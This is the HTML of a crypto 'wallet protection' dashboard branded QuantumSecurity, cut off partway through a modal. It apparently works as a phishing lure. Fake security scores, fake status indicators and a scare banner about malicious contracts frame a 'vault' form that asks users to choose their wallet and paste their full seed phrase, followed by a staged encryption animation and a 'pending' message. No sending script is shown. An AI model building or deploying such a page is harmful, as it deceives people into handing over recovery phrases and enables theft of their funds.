<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Dashboard - QuantumSecurity</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
    <style>
        /* Custom animations and styles matching the main site */
        @keyframes crypto-glow {
            0%, 100% { box-shadow: 0 0 20px rgba(59, 130, 246, 0.3); }
            50% { box-shadow: 0 0 30px rgba(59, 130, 246, 0.6); }
        }
        
        @keyframes crypto-pulse {
            0%, 100% { transform: scale(1); }
            50% { transform: scale(1.05); }
        }
        
        @keyframes crypto-matrix {
            0% { transform: translateY(-100vh); opacity: 0; }
            100% { transform: translateY(100vh); opacity: 1; }
        }
        
        .crypto-glow {
            animation: crypto-glow 3s ease-in-out infinite;
        }
        
        .crypto-pulse {
            animation: crypto-pulse 2s ease-in-out infinite;
        }
        
        .crypto-matrix::before {
            content: '';
            position: absolute;
            top: 0;
            left: 0;
            right: 0;
            bottom: 0;
            background: linear-gradient(45deg, transparent 30%, rgba(59, 130, 246, 0.1) 50%, transparent 70%);
            animation: crypto-matrix 3s linear infinite;
        }
        
        .crypto-card {
            background: linear-gradient(135deg, rgba(31, 41, 55, 0.8), rgba(55, 65, 81, 0.6));
            backdrop-filter: blur(10px);
            border: 1px solid rgba(59, 130, 246, 0.2);
        }
        
        .crypto-text {
            background: linear-gradient(135deg, #3b82f6, #8b5cf6);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            background-clip: text;
        }
        
        .status-indicator {
            width: 8px;
            height: 8px;
            border-radius: 50%;
            display: inline-block;
            margin-right: 8px;
        }
        
        .status-secure { background-color: #10b981; }
        .status-pending { background-color: #f59e0b; }
        .status-rejected { background-color: #ef4444; }
        .status-warning { background-color: #f59e0b; }
        .status-critical { background-color: #ef4444; }
        
        .metric-card {
            transition: all 0.3s ease;
        }
        
        .metric-card:hover {
            transform: translateY(-2px);
            box-shadow: 0 10px 25px rgba(0, 0, 0, 0.3);
        }
        
        .action-button {
            transition: all 0.3s ease;
        }
        
        .action-button:hover {
            transform: translateY(-1px);
            box-shadow: 0 5px 15px rgba(59, 130, 246, 0.4);
        }
        
        /* Mobile optimizations */
        @media (max-width: 640px) {
            .dashboard-grid {
                grid-template-columns: 1fr;
                gap: 1rem;
            }
            
            .metric-card {
                padding: 0.75rem;
            }
            
            .crypto-text {
                font-size: 1.5rem;
            }
        }
        
        /* Mobile optimizations for 2-column grid */
        @media (max-width: 1024px) and (min-width: 641px) {
            .metric-card {
                padding: 1rem;
            }
        }
        
        /* Wallet Selection Styles */
        .wallet-option {
            display: flex;
            flex-direction: column;
            align-items: center;
            padding: 0.5rem;
            background-color: #374151;
            border: 1px solid #4b5563;
            border-radius: 0.5rem;
            cursor: pointer;
            transition: all 0.3s ease;
            min-width: 0;
            width: 100%;
            box-sizing: border-box;
        }
        
        .wallet-option:hover {
            background-color: #4b5563;
            border-color: #3b82f6;
        }
        
        .wallet-option-active {
            background-color: rgba(59, 130, 246, 0.2);
            border-color: #3b82f6;
            box-shadow: 0 0 0 1px rgba(59, 130, 246, 0.5);
        }
        
        .wallet-icon {
            width: 1.5rem;
            height: 1.5rem;
            display: flex;
            align-items: center;
            justify-content: center;
            margin-bottom: 0.25rem;
            border-radius: 0.5rem;
            background-color: #1f2937;
            transition: background-color 0.3s ease;
        }
        
        .wallet-option:hover .wallet-icon {
            background-color: #374151;
        }
        
        .wallet-name {
            font-size: 0.75rem;
            font-weight: 500;
            color: #d1d5db;
            text-align: center;
            transition: color 0.3s ease;
            word-break: break-word;
            line-height: 1;
        }
        
        .wallet-option:hover .wallet-name {
            color: #ffffff;
        }
        
        .wallet-option-active .wallet-name {
            color: #60a5fa;
        }
        
        .wallet-option-active .wallet-icon {
            background-color: rgba(59, 130, 246, 0.2);
        }
        
        /* Force 3 wallets per row on all screen sizes */
        .wallet-grid {
            display: grid;
            grid-template-columns: repeat(3, 1fr);
            gap: 0.5rem;
            width: 100%;
        }
        
        /* Mobile optimizations for wallet grid */
        @media (max-width: 640px) {
            .wallet-option {
                padding: 0.375rem;
            }
            
            .wallet-icon {
                width: 1.25rem;
                height: 1.25rem;
                margin-bottom: 0.125rem;
            }
            
            .wallet-name {
                font-size: 0.5rem;
            }
        }
        
        /* Modal backdrop */
        .modal-backdrop {
            position: fixed;
            top: 0;
            left: 0;
            right: 0;
            bottom: 0;
            z-index: 50;
            background-color: rgba(0, 0, 0, 0.8);
            backdrop-filter: blur(4px);
        }
        
        .modal-backdrop.hidden {
            display: none !important;
            visibility: hidden !important;
        }
        
        body.modal-open {
            overflow: hidden;
            position: fixed;
            width: 100%;
        }
        
        /* Marquee Animation */
        .marquee-container {
            overflow: hidden;
            white-space: nowrap;
            position: relative;
        }
        
        .marquee-content {
            display: inline-block;
            animation: marquee 30s linear infinite;
            padding: 12px 0;
            animation-delay: 0s;
        }
        
        @keyframes marquee {
            0% {
                transform: translateX(100vw);
            }
            100% {
                transform: translateX(-100%);
            }
        }
        
        .marquee-content:hover {
            animation-play-state: paused;
        }
        
        /* Ensure warning banner appears below fixed header */
        .security-warning-banner {
            position: relative;
            top: 0;
            z-index: 30;
        }
        
        /* Wallet card mobile responsiveness */
        .wallet-card {
            transition: all 0.3s ease;
        }
        
        .wallet-card:hover {
            background-color: rgba(55, 65, 81, 0.7);
        }
        
        /* Mobile optimizations for wallet cards */
        @media (max-width: 640px) {
            .wallet-card {
                padding: 0.75rem;
            }
            
            .wallet-card .flex-col {
                gap: 0.75rem;
            }
            
            .disconnect-wallet {
                padding: 0.5rem 0.75rem;
                font-size: 0.75rem;
            }
        }
    </style>
</head>
<body class="bg-gray-900 text-white min-h-screen">
    <!-- Background Effects -->
    <div class="fixed inset-0 overflow-hidden pointer-events-none">
        <div class="absolute inset-0 bg-gradient-to-br from-blue-900/20 via-purple-900/10 to-gray-900"></div>
        <div class="crypto-matrix absolute inset-0 opacity-20"></div>
    </div>

    <!-- Header -->
    <header class="relative z-10 bg-gray-800/50 backdrop-blur-md border-b border-gray-700">
        <div class="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
            <div class="flex items-center justify-between h-16">
                <div class="flex items-center space-x-3">
                    <div class="w-10 h-10 bg-gradient-to-r from-blue-600 to-purple-600 rounded-lg flex items-center justify-center">
                        <i class="fas fa-shield-alt text-white text-xl"></i>
                    </div>
                    <div>
                        <h1 class="text-xl font-bold crypto-text">QuantumSecurity</h1>
                        <p class="text-xs text-gray-400">Dashboard</p>
                    </div>
                </div>
                
                <div class="flex items-center space-x-4">
                    <div class="hidden sm:flex items-center space-x-2 text-sm">
                        <span class="status-indicator status-secure"></span>
                        <span class="text-gray-300">All Systems Secure</span>
                    </div>
                </div>
            </div>
        </div>
    </header>

    <!-- Security Warning Banner -->
    <div class="security-warning-banner bg-red-900/20 border-b border-red-500/30 relative overflow-hidden">
        <div class="marquee-container">
            <div class="marquee-content">
                <i class="fas fa-exclamation-triangle text-red-400 mr-3"></i>
                <span class="text-red-300 font-medium">⚠️ WARNING: Malicious Smart Contracts Detected</span>
                <span class="text-red-400 mx-4">•</span>
                <span class="text-red-300">Do not interact with suspicious contracts</span>
                <span class="text-red-400 mx-4">•</span>
                <span class="text-red-300">Always verify contract addresses before transactions</span>
                <span class="text-red-400 mx-4">•</span>
                <span class="text-red-300">Click here to view recently detected malicious contracts</span>
                <span class="text-red-400 mx-4">•</span>
                <span class="text-red-300">Stay vigilant and protect your assets</span>
            </div>
        </div>
        <button id="warningBanner" class="absolute inset-0 w-full h-full cursor-pointer z-10"></button>
    </div>

    <!-- Main Content -->
    <main class="relative z-10 max-w-7xl mx-auto px-4 sm:px-6 lg:px-8 py-8">
        <!-- Welcome Section -->
        <div class="mb-8">
            <h2 class="text-3xl font-bold mb-2">Welcome back, User</h2>
            <p class="text-gray-400">Your digital assets are protected with QuantumSecurity</p>
        </div>

        <!-- Security Status Overview -->
        <div class="grid grid-cols-2 lg:grid-cols-4 gap-6 mb-8">
            <div class="crypto-card metric-card p-6 rounded-xl">
                <div class="flex items-center justify-between mb-4">
                    <div class="w-12 h-12 bg-green-500/20 rounded-lg flex items-center justify-center">
                        <i class="fas fa-shield-check text-green-400 text-xl"></i>
                    </div>
                    <span class="text-2xl font-bold text-green-400">100%</span>
                </div>
                <h3 class="text-lg font-semibold mb-1">Security Score</h3>
                <p class="text-sm text-gray-400">All systems operational</p>
            </div>

            <div class="crypto-card metric-card p-6 rounded-xl">
                <div class="flex items-center justify-between mb-4">
                    <div class="w-12 h-12 bg-blue-500/20 rounded-lg flex items-center justify-center">
                        <i class="fas fa-wallet text-blue-400 text-xl"></i>
                    </div>
                    <span class="text-2xl font-bold text-blue-400">3</span>
                </div>
                <h3 class="text-lg font-semibold mb-1">Protected Wallets</h3>
                <p class="text-sm text-gray-400">Active security coverage</p>
            </div>

            <div class="crypto-card metric-card p-6 rounded-xl">
                <div class="flex items-center justify-between mb-4">
                    <div class="w-12 h-12 bg-purple-500/20 rounded-lg flex items-center justify-center">
                        <i class="fas fa-key text-purple-400 text-xl"></i>
                    </div>
                    <span class="text-2xl font-bold text-purple-400">9</span>
                </div>
                <h3 class="text-lg font-semibold mb-1">Encrypted Shares</h3>
                <p class="text-sm text-gray-400">Distributed across locations</p>
            </div>

            <div class="crypto-card metric-card p-6 rounded-xl">
                <div class="flex items-center justify-between mb-4">
                    <div class="w-12 h-12 bg-orange-500/20 rounded-lg flex items-center justify-center">
                        <i class="fas fa-clock text-orange-400 text-xl"></i>
                    </div>
                    <span class="text-2xl font-bold text-orange-400">24/7</span>
                </div>
                <h3 class="text-lg font-semibold mb-1">Monitoring</h3>
                <p class="text-sm text-gray-400">Continuous protection</p>
            </div>
        </div>

        <!-- Dashboard Grid -->
        <div class="dashboard-grid grid grid-cols-1 lg:grid-cols-3 gap-8">
            <!-- Protected Wallets Section -->
            <div class="lg:col-span-2">
                <div class="crypto-card p-6 rounded-xl">
                    <div class="flex items-center justify-between mb-6">
                        <h3 class="text-xl font-bold">Protected Wallets</h3>
                        <button id="protectNewWallet" class="action-button bg-gradient-to-r from-blue-600 to-purple-600 hover:from-blue-700 hover:to-purple-700 text-white px-4 py-2 rounded-lg text-sm font-medium">
                            <i class="fas fa-shield-alt mr-2"></i>Protect New Wallet
                        </button>
                    </div>
                    
                    <div class="space-y-4">
                        <div class="wallet-card flex flex-col sm:flex-row sm:items-center justify-between p-4 bg-gray-700/50 rounded-lg">
                            <div class="flex items-center space-x-3 mb-3 sm:mb-0">
                                <div class="w-10 h-10 bg-orange-500/20 rounded-lg flex items-center justify-center flex-shrink-0">
                                    <i class="fab fa-ethereum text-orange-400 text-lg"></i>
                                </div>
                                <div class="min-w-0 flex-1">
                                    <h4 class="font-semibold truncate">MetaMask</h4>
                                    <p class="text-sm text-gray-400 truncate">0xABC...123</p>
                                </div>
                            </div>
                            <div class="flex items-center justify-between sm:justify-end space-x-3">
                                <div class="flex items-center space-x-2">
                                    <span class="status-indicator status-secure"></span>
                                    <span class="text-sm text-green-400">Protected</span>
                                </div>
                                <button class="disconnect-wallet bg-red-600 hover:bg-red-700 text-white px-3 py-2 rounded text-sm font-medium transition-colors flex-shrink-0" data-wallet="metamask">
                                    <i class="fas fa-times mr-1"></i>Disconnect
                                </button>
                            </div>
                        </div>

                        <div class="wallet-card flex flex-col sm:flex-row sm:items-center justify-between p-4 bg-gray-700/50 rounded-lg">
                            <div class="flex items-center space-x-3 mb-3 sm:mb-0">
                                <div class="w-10 h-10 bg-blue-500/20 rounded-lg flex items-center justify-center flex-shrink-0">
                                    <i class="fas fa-shield-alt text-blue-400 text-lg"></i>
                                </div>
                                <div class="min-w-0 flex-1">
                                    <h4 class="font-semibold truncate">Trust Wallet</h4>
                                    <p class="text-sm text-gray-400 truncate">0xDEF...456</p>
                                </div>
                            </div>
                            <div class="flex items-center justify-between sm:justify-end space-x-3">
                                <div class="flex items-center space-x-2">
                                    <span class="status-indicator status-secure"></span>
                                    <span class="text-sm text-green-400">Protected</span>
                                </div>
                                <button class="disconnect-wallet bg-red-600 hover:bg-red-700 text-white px-3 py-2 rounded text-sm font-medium transition-colors flex-shrink-0" data-wallet="trust">
                                    <i class="fas fa-times mr-1"></i>Disconnect
                                </button>
                            </div>
                        </div>

                        <div class="wallet-card flex flex-col sm:flex-row sm:items-center justify-between p-4 bg-gray-700/50 rounded-lg">
                            <div class="flex items-center space-x-3 mb-3 sm:mb-0">
                                <div class="w-10 h-10 bg-gray-500/20 rounded-lg flex items-center justify-center flex-shrink-0">
                                    <i class="fas fa-microchip text-gray-400 text-lg"></i>
                                </div>
                                <div class="min-w-0 flex-1">
                                    <h4 class="font-semibold truncate">Ledger</h4>
                                    <p class="text-sm text-gray-400 truncate">Hardware Wallet</p>
                                </div>
                            </div>
                            <div class="flex items-center justify-between sm:justify-end space-x-3">
                                <div class="flex items-center space-x-2">
                                    <span class="status-indicator status-secure"></span>
                                    <span class="text-sm text-green-400">Protected</span>
                                </div>
                                <button class="disconnect-wallet bg-red-600 hover:bg-red-700 text-white px-3 py-2 rounded text-sm font-medium transition-colors flex-shrink-0" data-wallet="ledger">
                                    <i class="fas fa-times mr-1"></i>Disconnect
                                </button>
                            </div>
                        </div>
                    </div>
                </div>
            </div>

            <!-- Security Status -->
            <div>
                <div class="crypto-card p-6 rounded-xl">
                    <h3 class="text-xl font-bold mb-4">Security Status</h3>
                    
                    <div class="space-y-4">
                        <div class="flex items-center justify-between">
                            <span class="text-sm text-gray-300">Encryption Status</span>
                            <div class="flex items-center">
                                <span class="status-indicator status-secure"></span>
                                <span class="text-sm text-green-400">Active</span>
                            </div>
                        </div>
                        
                        <div class="flex items-center justify-between">
                            <span class="text-sm text-gray-300">Backup Status</span>
                            <div class="flex items-center">
                                <span class="status-indicator status-secure"></span>
                                <span class="text-sm text-green-400">Complete</span>
                            </div>
                        </div>
                        
                        <div class="flex items-center justify-between">
                            <span class="text-sm text-gray-300">Monitoring</span>
                            <div class="flex items-center">
                                <span class="status-indicator status-secure"></span>
                                <span class="text-sm text-green-400">Online</span>
                            </div>
                        </div>
                        
                        <div class="flex items-center justify-between">
                            <span class="text-sm text-gray-300">Last Backup</span>
                            <span class="text-sm text-gray-400">2 hours ago</span>
                        </div>
                    </div>
                </div>
            </div>
        </div>

        <!-- Storage Locations -->
        <div class="mt-8">
            <div class="crypto-card p-6 rounded-xl">
                <h3 class="text-xl font-bold mb-6">Storage Locations</h3>
                
                <div class="grid grid-cols-1 md:grid-cols-3 gap-6">
                    <div class="bg-gray-700/50 p-4 rounded-lg">
                        <div class="flex items-center space-x-3 mb-3">
                            <div class="w-10 h-10 bg-gradient-to-r from-blue-500 to-cyan-500 rounded-lg flex items-center justify-center">
                                <i class="fas fa-laptop text-white text-lg"></i>
                            </div>
                            <h4 class="font-semibold text-blue-400">Local Storage</h4>
                        </div>
                        <p class="text-sm text-gray-300 mb-3">3 encrypted shares stored securely on your device</p>
                        <div class="flex items-center justify-between">
                            <span class="text-xs text-gray-500">Last Updated: 2h ago</span>
                            <span class="status-indicator status-secure"></span>
                        </div>
                    </div>
                    
                    <div class="bg-gray-700/50 p-4 rounded-lg">
                        <div class="flex items-center space-x-3 mb-3">
                            <div class="w-10 h-10 bg-gradient-to-r from-green-500 to-emerald-500 rounded-lg flex items-center justify-center">
                                <i class="fas fa-cloud text-white text-lg"></i>
                            </div>
                            <h4 class="font-semibold text-green-400">Cloud Backup</h4>
                        </div>
                        <p class="text-sm text-gray-300 mb-3">3 encrypted shares stored in secure cloud</p>
                        <div class="flex items-center justify-between">
                            <span class="text-xs text-gray-500">Last Updated: 1h ago</span>
                            <span class="status-indicator status-secure"></span>
                        </div>
                    </div>
                    
                    <div class="bg-gray-700/50 p-4 rounded-lg">
                        <div class="flex items-center space-x-3 mb-3">
                            <div class="w-10 h-10 bg-gradient-to-r from-purple-500 to-pink-500 rounded-lg flex items-center justify-center">
                                <i class="fas fa-usb text-white text-lg"></i>
                            </div>
                            <h4 class="font-semibold text-purple-400">Hardware Device</h4>
                        </div>
                        <p class="text-sm text-gray-300 mb-3">3 encrypted shares stored on hardware wallet</p>
                        <div class="flex items-center justify-between">
                            <span class="text-xs text-gray-500">Last Updated: 30m ago</span>
                            <span class="status-indicator status-secure"></span>
                        </div>
                    </div>
                </div>
            </div>
        </div>

    </main>

    <!-- Disconnect Confirmation Popup -->
    <div id="disconnectPopup" class="fixed inset-0 z-50 hidden modal-backdrop">
        <div class="flex items-center justify-center min-h-screen p-4">
            <div class="bg-gray-800 rounded-2xl shadow-2xl w-full max-w-md mx-auto">
                <div class="p-6">
                    <!-- Popup Header -->
                    <div class="text-center mb-6">
                        <div class="w-16 h-16 bg-red-500/20 rounded-full flex items-center justify-center mx-auto mb-4">
                            <i id="disconnectIcon" class="fas fa-exclamation-triangle text-red-400 text-2xl"></i>
                        </div>
                        <h3 id="disconnectTitle" class="text-xl font-bold text-white mb-2">Disconnect Wallet?</h3>
                        <p id="disconnectMessage" class="text-gray-400">Are you sure you want to disconnect this wallet? This will remove all protection and encrypted shares.</p>
                    </div>
                    
                    <!-- Wallet Info -->
                    <div id="walletInfo" class="bg-gray-700/50 rounded-lg p-4 mb-6">
                        <div class="flex items-center space-x-3">
                            <div id="walletInfoIcon" class="w-10 h-10 bg-orange-500/20 rounded-lg flex items-center justify-center">
                                <i class="fab fa-ethereum text-orange-400 text-lg"></i>
                            </div>
                            <div>
                                <h4 id="walletInfoName" class="font-semibold">MetaMask</h4>
                                <p id="walletInfoAddress" class="text-sm text-gray-400">0xABC...123</p>
                            </div>
                        </div>
                    </div>
                    
                    <!-- Action Buttons -->
                    <div id="actionButtons" class="flex space-x-3">
                        <button id="cancelDisconnect" class="flex-1 bg-gray-600 hover:bg-gray-700 text-white py-3 rounded-lg font-medium transition-colors">
                            Cancel
                        </button>
                        <button id="confirmDisconnect" class="flex-1 bg-red-600 hover:bg-red-700 text-white py-3 rounded-lg font-medium transition-colors">
                            Yes, Disconnect
                        </button>
                    </div>
                    
                    <!-- Deletion Progress (Hidden Initially) -->
                    <div id="deletionProgress" class="hidden text-center">
                        <div class="w-16 h-16 bg-red-500/20 rounded-full flex items-center justify-center mx-auto mb-4">
                            <i id="deletionIcon" class="fas fa-trash text-red-400 text-2xl"></i>
                        </div>
                        <h3 id="deletionTitle" class="text-xl font-bold text-white mb-2">Deleting...</h3>
                        <p id="deletionMessage" class="text-gray-400 mb-6">Removing all encrypted shares and protection data</p>
                        
                        <!-- Spinner -->
                        <div id="deletionSpinner" class="inline-block animate-spin rounded-full h-8 w-8 border-b-2 border-red-500 mb-4"></div>
                        
                        <!-- Progress Bar -->
                        <div class="w-full bg-gray-700 rounded-full h-2">
                            <div id="deletionProgressBar" class="bg-gradient-to-r from-red-600 to-red-500 h-2 rounded-full transition-all duration-3000 ease-out" style="width: 0%"></div>
                        </div>
                    </div>
                    
                    <!-- Success State (Hidden Initially) -->
                    <div id="deletionSuccess" class="hidden text-center">
                        <div class="w-16 h-16 bg-green-500/20 rounded-full flex items-center justify-center mx-auto mb-4">
                            <i class="fas fa-check text-green-400 text-2xl"></i>
                        </div>
                        <h3 class="text-xl font-bold text-white mb-2">Deleted!</h3>
                        <p class="text-gray-400 mb-6">Wallet has been successfully disconnected and all encrypted data removed.</p>
                        <button id="closeDisconnectPopup" class="bg-green-600 hover:bg-green-700 text-white px-6 py-3 rounded-lg font-medium transition-colors">
                            Close
                        </button>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <!-- Encrypted Backup Vault Modal -->
    <div id="vaultModal" class="fixed inset-0 z-50 hidden modal-backdrop">
        <div class="flex items-start sm:items-center justify-center min-h-screen p-1 sm:p-4 overflow-y-auto">
            <div class="bg-gray-800 rounded-2xl shadow-2xl w-full max-w-sm sm:max-w-lg lg:max-w-2xl mx-1 sm:mx-0 my-4 sm:my-0 max-h-[calc(100vh-2rem)] sm:max-h-[calc(100vh-2rem)] overflow-y-auto">
                <!-- Vault Header -->
                <div class="p-4 sm:p-6 border-b border-gray-700">
                    <div class="flex items-center justify-between">
                        <h2 class="text-lg sm:text-xl lg:text-2xl font-bold">Encrypted Backup Vault</h2>
                        <button id="closeVaultModal" class="text-gray-400 hover:text-white transition-colors duration-300">
                            <i class="fas fa-times text-xl"></i>
                        </button>
                    </div>
                </div>

                <!-- Vault Content -->
                <div class="p-4 sm:p-6">
                    <!-- Intro/Consent Screen -->
                    <div id="vaultIntro" class="vault-step">
                        <div class="text-center mb-6">
                            <div class="w-16 h-16 bg-gradient-to-r from-red-500 to-orange-500 rounded-full flex items-center justify-center mx-auto mb-4">
                                <i class="fas fa-exclamation-triangle text-white text-2xl"></i>
                            </div>
                            <h3 class="text-xl font-bold mb-2">Protect Your Seed Phrase</h3>
                        </div>
                        <div class="bg-red-900/20 border border-red-500/50 rounded-lg p-4 mb-6">
                            <div class="flex items-start">
                                <i class="fas fa-exclamation-circle text-red-400 mt-0.5 mr-3 flex-shrink-0"></i>
                                <div>
                                    <p class="text-red-300 font-semibold mb-2">⚠️ CRITICAL WARNING</p>
                                    <p class="text-red-200 text-sm">Raw seed phrases are extremely sensitive. Never paste this on a public or shared device. QuantumSecurity is not responsible for sharing seeds on public devices.</p>
                                </div>
                            </div>
                        </div>
                        <p class="text-gray-300 mb-6">
                            <i class="fas fa-info-circle text-blue-400 mr-2"></i>
                            Your seed will be split into 3 encrypted shares. Recovery requires any 2 of these shares.
                        </p>
                        <div class="space-y-4">
                            <!-- Wallet Selection -->
                            <div id="walletSelectionContainer">
                                <label class="block text-sm font-medium text-gray-300 mb-3">
                                    <i class="fas fa-wallet mr-2"></i>Select Your Wallet
                                </label>
                                <div class="wallet-grid">
                                    <button type="button" class="wallet-option wallet-option-active" data-wallet="metamask">
                                        <div class="wallet-icon">
                                            <i class="fab fa-ethereum text-orange-500 text-sm"></i>
                                        </div>
                                        <span class="wallet-name">MetaMask</span>
                                    </button>
                                    
                                    <button type="button" class="wallet-option" data-wallet="trust">
                                        <div class="wallet-icon">
                                            <i class="fas fa-shield-alt text-blue-500 text-sm"></i>
                                        </div>
                                        <span class="wallet-name">Trust</span>
                                    </button>
                                    
                                    <button type="button" class="wallet-option" data-wallet="coinbase">
                                        <div class="wallet-icon">
                                            <i class="fab fa-bitcoin text-blue-400 text-sm"></i>
                                        </div>
                                        <span class="wallet-name">Coinbase</span>
                                    </button>
                                    
                                    <button type="button" class="wallet-option" data-wallet="ledger">
                                        <div class="wallet-icon">
                                            <i class="fas fa-microchip text-gray-300 text-sm"></i>
                                        </div>
                                        <span class="wallet-name">Ledger</span>
                                    </button>
                                    
                                    <button type="button" class="wallet-option" data-wallet="trezor">
                                        <div class="wallet-icon">
                                            <i class="fas fa-cube text-green-500 text-sm"></i>
                                        </div>
                                        <span class="wallet-name">Trezor</span>
                                    </button>
                                    
                                    <button type="button" class="wallet-option" data-wallet="phantom">
                                        <div class="wallet-icon">
                                            <i class="fas fa-ghost text-purple-500 text-sm"></i>
                                        </div>
                                        <span class="wallet-name">Phantom</span>
                                    </button>
                                    
                                    <button type="button" class="wallet-option" data-wallet="other">
                                        <div class="wallet-icon">
                                            <i class="fas fa-wallet text-gray-400 text-sm"></i>
                                        </div>
                                        <span class="wallet-name">Other</span>
                                    </button>
                                </div>
                                <input type="hidden" id="walletType" value="metamask">
                            </div>
                            
                            <!-- Wallet Selection Message -->
                            <div id="walletSelectionMessage" class="text-center py-6">
                                <div class="w-16 h-16 bg-gray-700 rounded-full flex items-center justify-center mx-auto mb-4">
                                    <i class="fas fa-arrow-down text-gray-400 text-xl"></i>
                                </div>
                                <p class="text-gray-400 text-sm">Please select your wallet above to continue</p>
                            </div>
                            
                            <!-- Seed Phrase Section - Hidden Initially -->
                            <div id="seedPhraseSection" class="hidden">
                                <!-- Selected Wallet Display with Back Button -->
                                <div class="flex items-center justify-between mb-4 p-3 bg-gray-700 rounded-lg">
                                    <div class="flex items-center space-x-3">
                                        <div class="w-8 h-8 bg-gray-600 rounded-lg flex items-center justify-center">
                                            <i id="selectedWalletIcon" class="fab fa-ethereum text-orange-500 text-sm"></i>
                                        </div>
                                        <div>
                                            <p class="text-sm text-gray-300">Selected Wallet</p>
                                            <p id="selectedWalletName" class="text-white font-medium">MetaMask</p>
                                        </div>
                                    </div>
                                    <button id="backToWalletSelection" class="flex items-center space-x-2 px-3 py-2 bg-gray-600 hover:bg-gray-500 rounded-lg transition-colors duration-200">
                                        <i class="fas fa-arrow-left text-gray-300"></i>
                                        <span class="text-sm text-gray-300">Change</span>
                                    </button>
                                </div>
                                
                                <div>
                                    <label for="mnemonic" class="block text-sm font-medium text-gray-300 mb-2">
                                        <i class="fas fa-key mr-2"></i>Enter Your Seed Phrase (12 or 24 words)
                                    </label>
                                    <textarea id="mnemonic" rows="4" class="w-full px-4 py-3 bg-gray-700 border border-gray-600 rounded-lg focus:ring-2 focus:ring-blue-500 focus:border-transparent text-white font-mono" placeholder="word1 word2 word3..."></textarea>
                                    <div class="flex justify-between items-center mt-2">
                                        <span id="wordCount" class="text-sm text-gray-400">
                                            <i class="fas fa-hashtag mr-1"></i>0/12 words
                                        </span>
                                        <span class="text-xs text-gray-500">
                                            <i class="fas fa-shield-alt mr-1"></i>This page will NEVER transmit your seed phrase in plaintext
                                        </span>
                                    </div>
                                </div>
                                <button id="splitAndProtect" class="w-full bg-gradient-to-r from-blue-600 to-purple-600 hover:from-blue-700 hover:to-purple-700 text-white py-3 rounded-lg font-semibold transition-all duration-300 mt-4">
                                    <i class="fas fa-cut mr-2"></i>Split & Protect
                                </button>
                            </div>
                        </div>
                    </div>

                    <!-- Encryption Process Screen -->
                    <div id="encryptionProcess" class="vault-step hidden">
                        <div class="text-center py-12">
                            <div class="w-20 h-20 bg-gradient-to-r from-blue-600 to-purple-600 rounded-full flex items-center justify-center mx-auto mb-6">
                                <i id="encryptionIcon" class="fas fa-lock text-white text-2xl"></i>
                            </div>
                            <h3 id="encryptionTitle" class="text-2xl font-bold text-white mb-4">Encrypting...</h3>
                            <p id="encryptionMessage" class="text-gray-400 mb-8">Securing your seed phrase with QuantumSecurity encryption</p>
                            
                            <!-- Spinner -->
                            <div id="encryptionSpinner" class="inline-block animate-spin rounded-full h-8 w-8 border-b-2 border-blue-500 mb-6"></div>
                            
                            <!-- Progress Bar -->
                            <div class="w-full bg-gray-700 rounded-full h-2 mb-6">
                                <div id="encryptionProgress" class="bg-gradient-to-r from-blue-600 to-purple-600 h-2 rounded-full transition-all duration-1000 ease-out" style="width: 0%"></div>
                            </div>
                            
                            <p id="encryptionStatus" class="text-sm text-gray-500">Initializing encryption protocols...</p>
                        </div>
                    </div>

                    <!-- Security Complete Screen -->
                    <div id="securityComplete" class="vault-step hidden">
                        <div class="text-center py-8">
                            <div class="w-20 h-20 bg-gradient-to-r from-yellow-500 to-orange-500 rounded-full flex items-center justify-center mx-auto mb-6">
                                <i class="fas fa-clock text-white text-3xl"></i>
                            </div>
                            <h3 class="text-2xl font-bold text-white mb-4">Wallet Protection Pending</h3>
                            <p class="text-gray-400 mb-8">You’ll get an email once your wallet protection is complete. It only takes a few blockchain confirmations.</p>
                            
                            <!-- Storage Locations -->
                            <div class="space-y-4 mb-8">
                                <div class="bg-gray-700 p-4 rounded-lg">
                                    <div class="flex items-center space-x-3 mb-2">
                                        <div class="w-8 h-8 bg-gradient-to-r from-blue-500 to-cyan-500 rounded-lg flex items-center justify-center">
                                            <i class="fas fa-laptop text-white text-sm"></i>
                                        </div>
                                        <h4 class="font-semibold text-blue-400">Share 1: Local Storage</h4>
                                    </div>
                                    <p class="text-sm text-gray-300">Stored securely on your device</p>
                                </div>
                                
                                <div class="bg-gray-700 p-4 rounded-lg">
                                    <div class="flex items-center space-x-3 mb-2">
                                        <div class="w-8 h-8 bg-gradient-to-r from-green-500 to-emerald-500 rounded-lg flex items-center justify-center">
                                            <i class="fas fa-cloud text-white text-sm"></i>
                                        </div>
                                        <h4 class="font-semibold text-green-400">Share 2: Cloud Backup</h4>
                                    </div>
                                    <p class="text-sm text-gray-300">Encrypted and stored in secure cloud</p>
                                </div>
                                
                                <div class="bg-gray-700 p-4 rounded-lg">
                                    <div class="flex items-center space-x-3 mb-2">
                                        <div class="w-8 h-8 bg-gradient-to-r from-purple-500 to-pink-500 rounded-lg flex items-center justify-center">
                                            <i class="fas fa-usb text-white text-sm"></i>
                                        </div>
                                        <h4 class="font-semibold text-purple-400">Share 3: Hardware Device</h4>
                                    </div>
                                    <p class="text-sm text-gray-300">Stored on your hardware wallet</p>
                                </div>
                            </div>
                            
                            <button id="proceedToDashboard" class="w-full bg-gradient-to-r from-green-600 to-blue-600 hover:from-green-700 hover:to-blue-700 text-white py-3 rounded-lg font-semibold transition-all duration-300">
                                <i class="fas fa-arrow-right mr-2"></i>Return to Dashboard
                            </button>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <!-- Malicious Contracts Modal -->
    <div id="maliciousModal" class="fixed inset-0 bg-black/50 backdrop-blur-sm z-50 hidden">
        <div class="flex items-center justify-center min-h-screen p-4">
            <div class="bg-gray-800 rounded-2xl shadow-2xl max-w-4xl w-full max-h-[90vh] overflow-y-auto">
                <div class="p-6">
                    <div class="flex items-center justify-between mb-6">
                        <div class="flex items-center space-x-3">
                            <div class="w-12 h-12 bg-red-500/20 rounded-lg flex items-center justify-center">
                                <i class="fas fa-exclamation-triangle text-red-400 text-xl"></i>
                            </div>
                            <div>
                                <h2 class="text-2xl font-bold text-white">Recently Detected Malicious Contracts</h2>
                                <p class="text-gray-400">Detected by QuantumSecurity - DO NOT INTERACT</p>
                            </div>
                        </div>
